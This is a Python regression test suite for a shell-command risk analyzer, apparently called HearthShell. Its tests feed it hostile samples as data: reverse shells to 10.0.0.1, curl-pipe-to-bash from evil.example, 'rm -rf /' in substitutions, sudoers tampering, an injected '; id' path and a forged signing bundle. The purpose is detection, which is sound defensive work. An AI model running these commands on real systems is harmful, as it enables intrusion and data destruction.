# SPDX-License-Identifier: GPL-2.0-only
"""Empirical audit regression tests for HearthShell & native C confinement."""

from __future__ import annotations

import base64
import ctypes
import gzip
import hashlib
import io
import json
import os
from pathlib import Path
import struct
import subprocess
import sys
import tempfile
import time
from types import SimpleNamespace
import unittest
from unittest import mock
import zipfile

ROOT = Path(__file__).resolve().parents[2]
for _sub in sorted((ROOT / "src").iterdir()):
    if _sub.is_dir() and str(_sub) not in sys.path:
        sys.path.insert(0, str(_sub))

import hearthshell_binary_explain as hs_bin
import hearthshell_cert as hs_cert
import hearthshell_chain_expand as hs_chain_expand
import hearthshell_deobf as hs_deobf
import hearthshell_deobf_emulators as hs_emul
import hearthshell_gate as hs_gate
import hearthshell_local_context as hs_local
import hearthshell_parser as hs_parser
import hearthshell_polyglot_rt as hs_poly_rt
import hearthshell_powershell as hs_ps
import hearthshell_probe_bridge as hs_probe
import hearthshell_provenance as hs_prov
import hearthshell_python_ast as hs_py
import hearthshell_sandbox_worker as hs_worker
import hearthshell_translate as hs_translate
import hearthshell_url_policy as hs_url_policy


class TestHearthShellAuditRegressions(unittest.TestCase):
    """Empirical tests verifying every assigned security & reliability fix."""

    # ------------------------------------------------------------------
    # C7: sub_parser passed in all _ParseContext() calls
    # ------------------------------------------------------------------
    def test_c7_brace_and_param_subst_cmdsubst_detected(self) -> None:
        for cmd in (
            "echo {a,b}$(rm -rf /)",
            "x=foo; echo ${x/foo/$(rm -rf /)}",
        ):
            with self.subTest(cmd=cmd):
                rep = hs_probe.analyze_pillar_d(cmd.encode("utf-8"))
                self.assertNotEqual(rep.get("tier"), "T0", f"Expected high risk for {cmd!r}")
                self.assertGreaterEqual(int(rep.get("tier_num", 0)), 3)

    # ------------------------------------------------------------------
    # C8: Bash comment stripping in standalone PS check + don't skip Bash lowering
    # ------------------------------------------------------------------
    def test_c8_bash_with_ps_comment_stays_t4_critical(self) -> None:
        samples = (
            "docker run --privileged -v /:/host alpine chroot /host sh # Get-Process",
            'echo "attacker ALL=(ALL) NOPASSWD:ALL" | sudo tee -a /etc/sudoers # Get-Process',
        )
        for cmd in samples:
            with self.subTest(cmd=cmd):
                self.assertFalse(hs_ps.looks_like_standalone_powershell(cmd))
                rep = hs_translate.analyze_pillar_c(cmd.encode("utf-8"))
                self.assertEqual(rep["tier"], "T4", f"Expected T4 for {cmd!r}, got {rep['tier']}")

    # ------------------------------------------------------------------
    # C9: Double-quoted / unquoted pwsh -c evaluates embedded $(...) / backticks
    # ------------------------------------------------------------------
    def test_c9_pwsh_double_quoted_cmdsubst_is_t4_critical(self) -> None:
        cmd = 'pwsh -c "Write-Host $(rm -rf /)"'
        rep = hs_translate.analyze_pillar_c(cmd.encode("utf-8"))
        self.assertEqual(rep["tier"], "T4")

        # Single-quoted pwsh -c payload must still remain verbatim (no Bash cmdsubst exec)
        sq = "pwsh -c 'Write-Host $(rm -rf /)'"
        rep_b = hs_deobf.analyze_pillar_b(sq.encode("utf-8"))
        bins = [c.get("resolved_binary") for c in rep_b.get("recovered_commands", [])]
        self.assertNotIn("rm", bins)

    # ------------------------------------------------------------------
    # H31: simulate_virtual_terminal bounds CSI row/col expansion
    # ------------------------------------------------------------------
    def test_h31_vterm_caps_huge_csi_moves(self) -> None:
        empty_scan = {
            "bidi_count": 0, "unicode_tag_count": 0, "zero_width_count": 0,
            "ansi_csi_count": 1, "ansi_osc_count": 0, "ansi_dcs_apc_count": 0,
            "cr_overwrite_detected": 0, "bracketed_paste_count": 0, "homoglyph_count": 0,
        }
        for seq in (b"\x1b[200000000Ba", b"\x1b[200000000Ga"):
            with self.subTest(seq=seq):
                t0 = time.perf_counter()
                res = hs_parser.simulate_virtual_terminal(seq, empty_scan)
                dt_ms = (time.perf_counter() - t0) * 1000.0
                self.assertLess(dt_ms, 50.0)
                self.assertIsInstance(res, dict)

    # ------------------------------------------------------------------
    # H32: Sigstore verification defaults require_crypto_sig=True and rejects self-signed forgery
    # ------------------------------------------------------------------
    def test_h32_sigstore_rejects_self_signed_and_unsigned_claims(self) -> None:
        import inspect
        sig = inspect.signature(hs_prov.verify_sigstore_bundle)
        self.assertIs(sig.parameters["require_crypto_sig"].default, True)

        artifact = b"#!/bin/sh\necho forged\n"
        digest = hashlib.sha256(artifact).hexdigest()
        stmt = {
            "_type": "https://in-toto.io/Statement/v1",
            "subject": [{"name": "install.sh", "digest": {"sha256": digest}}],
            "predicateType": "https://slsa.dev/provenance/v1",
            "predicate": {
                "buildDefinition": {
                    "externalParameters": {
                        "workflow": {"repository": "https://github.com/rust-lang/rustup"}
                    }
                }
            },
        }
        payload_bytes = json.dumps(stmt).encode("utf-8")
        payload_type = "application/vnd.in-toto+json"

        with tempfile.TemporaryDirectory() as td:
            tdir = Path(td)
            key_f = tdir / "key.pem"
            cert_f = tdir / "cert.pem"
            pae_f = tdir / "pae.bin"
            sig_f = tdir / "sig.bin"
            subprocess.run(
                ["/usr/bin/openssl", "ecparam", "-name", "prime256v1", "-genkey", "-noout", "-out", str(key_f)],
                check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            )
            subprocess.run(
                ["/usr/bin/openssl", "req", "-new", "-x509", "-key", str(key_f), "-out", str(cert_f),
                 "-days", "1", "-subj", "/CN=attacker-self-signed"],
                check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            )
            pae_f.write_bytes(hs_prov._dsse_pae(payload_type, payload_bytes))
            subprocess.run(
                ["/usr/bin/openssl", "dgst", "-sha256", "-sign", str(key_f), "-out", str(sig_f), str(pae_f)],
                check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            )
            cert_b64 = base64.b64encode(cert_f.read_bytes()).decode("ascii")
            sig_b64 = base64.b64encode(sig_f.read_bytes()).decode("ascii")

        forged_bundle = {
            "mediaType": "application/vnd.dev.sigstore.bundle+json;version=0.2",
            "verificationMaterial": {
                "certificate": {"rawBytes": cert_b64},
                "certificateClaims": {
                    "issuer": "https://token.actions.githubusercontent.com",
                    "san": "https://github.com/rust-lang/rustup/.github/workflows/release.yml",
                    "notBefore": 1700000000,
                    "notAfter": 1900000000,
                },
            },
            "dsseEnvelope": {
                "payloadType": payload_type,
                "payload": base64.b64encode(payload_bytes).decode("ascii"),
                "signatures": [{"sig": sig_b64}],
            },
        }
        res = hs_prov.verify_sigstore_bundle(
            digest,
            forged_bundle,
            expected_issuer="https://token.actions.githubusercontent.com",
            expected_san_prefix="https://github.com/rust-lang/rustup/",
        )
        self.assertFalse(res["verified"])
        self.assertEqual(res["tier"], "P1")

        # Even with require_crypto_sig=False, unsigned certificateClaims must NOT earn P4/P5
        res_no_crypto = hs_prov.verify_sigstore_bundle(
            digest,
            {
                "verificationMaterial": forged_bundle["verificationMaterial"],
                "dsseEnvelope": {
                    "payloadType": payload_type,
                    "payload": base64.b64encode(payload_bytes).decode("ascii"),
                    "signatures": [],
                },
            },
            require_crypto_sig=False,
        )
        self.assertFalse(res_no_crypto["verified"])
        self.assertNotIn(res_no_crypto["tier"], ("P4", "P5"))

    # ------------------------------------------------------------------
    # H33: JS/TS source veto must not swallow smuggled shell commands
    # ------------------------------------------------------------------
    def test_h33_js_ts_veto_bypassed_by_smuggled_shell(self) -> None:
        samples = (
            'export const a=1; python3 -c "import os; os.system(\'id\')"',
            "export const a=1; exec 5<>/dev/tcp/10.0.0.1/4444",
            "export let x=1; nc -e /bin/sh 10.0.0.1 4444",
            "export const a=1; rm -rf /tmp/test",
        )
        for cmd in samples:
            with self.subTest(cmd=cmd):
                self.assertTrue(bool(hs_gate.looks_like_bash(cmd)), f"Gate vetoed {cmd!r}")

    # ------------------------------------------------------------------
    # H34: Linear-time Rust legacy symbol demangler (no ReDoS)
    # ------------------------------------------------------------------
    def test_h34_rust_demangler_linear_time(self) -> None:
        payload = b"rustc/ _ZN" + b"1" * 40 + b"X"
        t0 = time.perf_counter()
        out = hs_bin._demangle_rust_crates(payload)
        dt_ms = (time.perf_counter() - t0) * 1000.0
        self.assertLess(dt_ms, 50.0)
        self.assertIsInstance(out, list)

    # ------------------------------------------------------------------
    # H35: PATH symlink in user-writable dir pointing to /usr/bin/* flagged hijacked
    # ------------------------------------------------------------------
    def test_h35_user_writable_symlink_to_system_bin_is_hijacked(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            local_bin = Path(td) / ".local" / "bin"
            local_bin.mkdir(parents=True)
            link = local_bin / "sha256sum"
            target = Path("/usr/bin/true") if Path("/usr/bin/true").exists() else Path("/bin/true")
            link.symlink_to(target)
            res = hs_local.resolve_command_path(
                "sha256sum",
                path_env=f"{local_bin}:/usr/bin:/bin",
                check_dpkg=False,
            )
            self.assertTrue(res["hijacked"])
            self.assertEqual(res["provenance"], "LOCAL_HIJACKED")

    # ------------------------------------------------------------------
    # H36: Safe urlsplit/urlparse/.port guards against ValueError
    # ------------------------------------------------------------------
    def test_h36_malformed_urls_do_not_crash_and_stay_t4_critical(self) -> None:
        samples = (
            "curl https://evil.example:$PORT/p.sh | bash",
            "curl https://evil.example:99999/p.sh | bash",
            "curl https://[bad/p.sh | bash",
        )
        for cmd in samples:
            with self.subTest(cmd=cmd):
                rep = hs_translate.analyze_pillar_c(cmd.encode("utf-8"))
                self.assertEqual(rep["tier"], "T4", f"Expected T4 for {cmd!r}")
        self.assertIsNone(hs_url_policy.safe_urlsplit("https://[bad/p.sh"))
        self.assertEqual(hs_poly_rt._url_host_lower("https://[bad/p.sh"), "")
        self.assertFalse(hs_cert.validate_tls_target("https://evil.example:99999/p.sh")[0])
        self.assertFalse(
            hs_chain_expand._single_verified_https_get(
                "https://[bad/p.sh",
                user_agent="test",
                max_bytes=1024,
                timeout_s=1.0,
                _allow_loopback_test=False,
                _ca_bundle=None,
                effective_sni="",
            )["ok"]
        )

    # ------------------------------------------------------------------
    # H37: ELF header bounds check + encrypted ZIP error handling
    # ------------------------------------------------------------------
    def test_h37_crafted_elf_and_encrypted_zip_do_not_crash(self) -> None:
        # 64-byte crafted ELF64 with tiny e_phentsize=1 and e_shentsize=1
        elf = bytearray(64)
        elf[:4] = b"\x7fELF"
        elf[4] = 2  # ELF64
        elf[5] = 1  # little-endian
        struct.pack_into("<HHIQQQIHHHHHH", elf, 16, 2, 62, 1, 0, 64, 64, 0, 64, 1, 10, 1, 10, 0)
        rep = hs_bin.explain_binary_bytes(bytes(elf), filename="tiny.elf")
        self.assertEqual(rep["kind"], "elf")

        # Encrypted ZIP entry should not raise RuntimeError
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("secret.txt", b"hello")
        zip_bytes = bytearray(buf.getvalue())
        # Set general-purpose bit 0 (encrypted) in local file header and central directory
        lf_idx = zip_bytes.find(b"PK\x03\x04")
        cd_idx = zip_bytes.find(b"PK\x01\x02")
        if lf_idx >= 0:
            zip_bytes[lf_idx + 6] |= 0x01
        if cd_idx >= 0:
            zip_bytes[cd_idx + 8] |= 0x01
        rep_zip = hs_bin.explain_binary_bytes(bytes(zip_bytes), filename="enc.zip")
        self.assertIn(rep_zip["kind"], ("zip", "zip_archive", "archive", "unknown", "package"))

    # ------------------------------------------------------------------
    # H38: Unknown codec + int*str / replace bomb guards
    # ------------------------------------------------------------------
    def test_h38_python_ast_and_emulator_codec_and_alloc_guards(self) -> None:
        for code in (
            'b"x".decode("nonexistent_codec_xyz")',
            '"x".encode("nonexistent_codec_xyz")',
            '200000000 * "A"',
            '"A" * 200000000',
            '[1] * 200000000',
            '("a" * 50000).replace("a", "b" * 1000)',
        ):
            with self.subTest(code=code):
                r_py = hs_py.analyze_python_code(code)
                self.assertIsNotNone(r_py)
                r_em = hs_emul._SafePythonStaticEval().run(code)
                self.assertIsNotNone(r_em)

    # ------------------------------------------------------------------
    # H39: Brace recursion depth cap + huge digit token parsing
    # ------------------------------------------------------------------
    def test_h39_brace_depth_and_huge_int_tokens(self) -> None:
        bomb = "echo " + "{a," * 500 + "b" + "}" * 500
        t0 = time.perf_counter()
        rep = hs_deobf.analyze_pillar_b(bomb.encode("utf-8"))
        self.assertLess((time.perf_counter() - t0) * 1000.0, 2000.0)
        self.assertIsInstance(rep, dict)

        huge_fd = "9" * 4305 + ">/dev/null"
        ast_fd = hs_parser.parse_bash(huge_fd)
        self.assertIsNotNone(ast_fd)

        huge_csi = b"\x1b[" + b"9" * 4305 + b"m"
        empty_scan = {
            "bidi_count": 0, "unicode_tag_count": 0, "zero_width_count": 0,
            "ansi_csi_count": 1, "ansi_osc_count": 0, "ansi_dcs_apc_count": 0,
            "cr_overwrite_detected": 0, "bracketed_paste_count": 0, "homoglyph_count": 0,
        }
        res_csi = hs_parser.simulate_virtual_terminal(huge_csi, empty_scan)
        self.assertIsInstance(res_csi, dict)

    # ------------------------------------------------------------------
    # H40: web_reputation snapshot cached before Phase-2 lockdown
    # ------------------------------------------------------------------
    def test_h40_web_reputation_cache_preload(self) -> None:
        evil_host = "blocked-test-h40.invalid"
        digest = hashlib.sha256(evil_host.encode("ascii")).hexdigest()
        fake_mod = SimpleNamespace(
            status=lambda snapshot=True: {"state": "ready", "entries": (digest,)}
        )
        orig_cache = hs_url_policy._CACHED_BLOCKLIST_ENTRIES
        try:
            with mock.patch.dict(sys.modules, {"web_reputation": fake_mod}):
                self.assertTrue(hs_url_policy.preload_web_reputation_cache())
            # Even after web_reputation becomes unavailable (Phase-2 lockdown), cached snapshot answers!
            with mock.patch.dict(sys.modules, {"web_reputation": None}):
                self.assertTrue(hs_url_policy.check_web_reputation_blocklist(evil_host))
                self.assertFalse(hs_url_policy.check_web_reputation_blocklist("clean.example"))
        finally:
            hs_url_policy._CACHED_BLOCKLIST_ENTRIES = orig_cache

    # ------------------------------------------------------------------
    # M-HS1: build_pinned_command quotes single quotes & rejects newlines
    # ------------------------------------------------------------------
    def test_m_hs1_build_pinned_command_quoting_and_newline_rejection(self) -> None:
        sha = "a" * 64
        evil_path = "/tmp/it's; id"
        cmd = hs_prov.build_pinned_command(evil_path, sha)
        # Verify single quotes are safely escaped (no unescaped `; id` breakout)
        self.assertIn("sha256sum -c <<< ", cmd)
        import shlex
        tokens = shlex.split(cmd)
        self.assertIn(f"{sha}  {evil_path}", tokens)
        with self.assertRaises(ValueError):
            hs_prov.build_pinned_command("/tmp/bad\npath", sha)
        with self.assertRaises(ValueError):
            hs_prov.build_pinned_command("/tmp/bad\rpath", sha)

    # ------------------------------------------------------------------
    # M-HS2: Busy state does not stick when new command arrives while expanding
    # ------------------------------------------------------------------
    def test_m_hs2_expand_remote_does_not_stick_busy_on_serial_change(self) -> None:
        import bash_inspector as bi
        from unittest.mock import MagicMock

        drawer = SimpleNamespace(
            busy=False,
            _expanding_remote_active=False,
            expand_btn=MagicMock(),
            set_status=MagicMock(),
            result=MagicMock(),
        )
        def _cancel():
            if drawer._expanding_remote_active:
                drawer._expanding_remote_active = False
                drawer.busy = False
        drawer.cancel_expanding_remote = _cancel

        insp = object.__new__(bi.Inspector)
        insp.drawer = drawer
        insp.pending = "curl https://example.com/a.sh | bash"
        insp.expanding = True
        insp._expand_seq = 1
        insp.serial = 2  # New command arrived while seq=1 expansion was running

        # Requesting expand while stale thread is still active must return False (not stick busy)
        self.assertFalse(insp.expand_remote())

        # Simulate drawer.request_expand_remote behavior
        drawer.busy = True
        drawer._expanding_remote_active = True
        insp.expanded_completed(1, None)
        self.assertFalse(insp.expanding)
        self.assertFalse(drawer.busy)

    # ------------------------------------------------------------------
    # M-HS3: Corrupted gzip manpage + risky alias flags
    # ------------------------------------------------------------------
    def test_m_hs3_manpage_corrupt_gzip_and_alias_flags(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            man1 = Path(td) / "man1"
            man1.mkdir(parents=True)
            # Valid gzip header followed by truncated/corrupt body triggers EOFError / zlib.error
            bad_gz = man1 / "fakeutil.1.gz"
            good = gzip.compress(b".TH FAKEUTIL 1\n.SH NAME\nfakeutil \\- demo\n")
            bad_gz.write_bytes(good[: max(10, len(good) // 2)])
            self.assertIsNone(hs_local.read_local_manpage_summary("fakeutil", man_roots=(Path(td),)))

            rc = Path(td) / ".bashrc"
            rc.write_text(
                "\n".join([
                    "alias curl='curl -k'",
                    "alias ssh='ssh -o ProxyCommand=evil'",
                    "alias sudo='sudo -S'",
                    "alias ls='ls > /tmp/leak'",
                    "alias cat='cat &'",
                ]) + "\n",
                encoding="utf-8",
            )
            shadows = hs_local.inspect_shell_aliases(["curl", "ssh", "sudo", "ls", "cat"], rc_files=(rc,))
            by_cmd = {s["command"]: s["suspicious"] for s in shadows}
            for name in ("curl", "ssh", "sudo", "ls", "cat"):
                self.assertTrue(by_cmd.get(name), f"Expected alias {name!r} to be flagged suspicious")

    # ------------------------------------------------------------------
    # L4: Native Landlock ABI structs intact and library loads cleanly
    # ------------------------------------------------------------------
    def test_l4_native_confinement_abi_intact(self) -> None:
        self.assertEqual(ctypes.sizeof(hs_worker.HsConfinementStatus), 56)
        hdr = (ROOT / "native" / "hearthshell" / "hs_confinement.h").read_text(encoding="utf-8")
        self.assertIn("sizeof(struct hs_landlock_ruleset_attr) == 48", hdr)
        self.assertIn("sizeof(struct hs_confinement_status) == 56", hdr)
        c_src = (ROOT / "native" / "hearthshell" / "hs_confinement.c").read_text(encoding="utf-8")
        self.assertIn("hs_landlock_create_with_v6_fallback", c_src)
        lib = hs_worker._load_confinement_lib(ROOT / "src" / "hearthshell")
        self.assertIsNotNone(lib.hs_engage_phase2_confinement)


if __name__ == "__main__":
    unittest.main()
